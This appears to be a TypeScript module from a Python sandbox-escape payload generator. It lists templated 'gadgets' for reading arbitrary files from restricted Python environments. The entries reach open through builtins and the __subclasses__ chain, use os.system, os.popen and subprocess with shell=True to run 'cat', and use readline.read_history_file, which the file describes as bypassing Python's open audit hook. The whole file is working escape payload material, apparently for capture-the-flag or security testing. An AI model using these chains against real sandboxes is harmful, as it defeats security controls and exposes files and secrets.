import type { Gadget } from '../types';

export const fileGadgets: Gadget[] = [
  // === Direct file read (no dependencies) ===
  {
    id: 'file_open_read',
    description: 'open(path).read() — simplest file read',
    produces: 'file_read',
    requires: {},
    template: 'open({path}).read()',
    priority: 0,
  },
  {
    id: 'file_print_open',
    description: 'print(open(path).read()) — file read with stdout output',
    produces: 'file_read',
    requires: {},
    template: 'print(open({path}).read())',
    priority: 1,
  },

  // === File read via __builtins__ ===
  {
    id: 'file_builtins_open',
    description: "builtins['open'](path).read()",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    template: "{builtins}['open']({path}).read()",
    priority: 2,
  },
  {
    id: 'file_builtins_open_dict',
    description: "builtins.__dict__['open'](path).read()",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    template: "{builtins}.__dict__['open']({path}).read()",
    priority: 3,
  },
  {
    id: 'file_print_builtins_open',
    description: "print(builtins['open'](path).read())",
    produces: 'file_read',
    requires: { builtins: 'builtins' },
    template: "print({builtins}['open']({path}).read())",
    priority: 2,
  },

  // === File read via os ===
  {
    id: 'file_os_system_cat',
    description: "os.system('cat ' + path) — shell-based file read",
    produces: 'file_read',
    requires: { os: 'os_module' },
    template: "{os}.system('cat ' + {path})",
    priority: 5,
  },
  {
    id: 'file_os_popen_cat',
    description: "os.popen('cat ' + path).read() — shell capture",
    produces: 'file_read',
    requires: { os: 'os_module' },
    template: "{os}.popen('cat ' + {path}).read()",
    priority: 4,
  },

  // === File read via subprocess ===
  {
    id: 'file_subprocess_cat',
    description: "subprocess.check_output('cat ' + path, shell=True)",
    produces: 'file_read',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.check_output('cat ' + {path}, shell=True)",
    priority: 4,
  },

  // === Audit hook bypass: file read without triggering open audit event ===
  {
    id: 'file_readline_history',
    description: 'readline.read_history_file(path) — bypasses open audit hook',
    produces: 'file_read',
    requires: {},
    template: 'readline.read_history_file({path}) or readline.get_history_item(1)',
    priority: 10,
  },

  // === File read via subclass chain ===
  {
    id: 'file_subclass_open',
    description: "subclass → globals → builtins → open(path).read()",
    produces: 'file_read',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['open']({path}).read()",
    priority: 6,
  },

  // === File read via one-liner import io ===
  {
    id: 'file_import_io_open',
    description: "__import__('io').open(path).read() — import io inline",
    produces: 'file_read',
    requires: {},
    template: "__import__('io').open({path}).read()",
    priority: 5,
  },
];
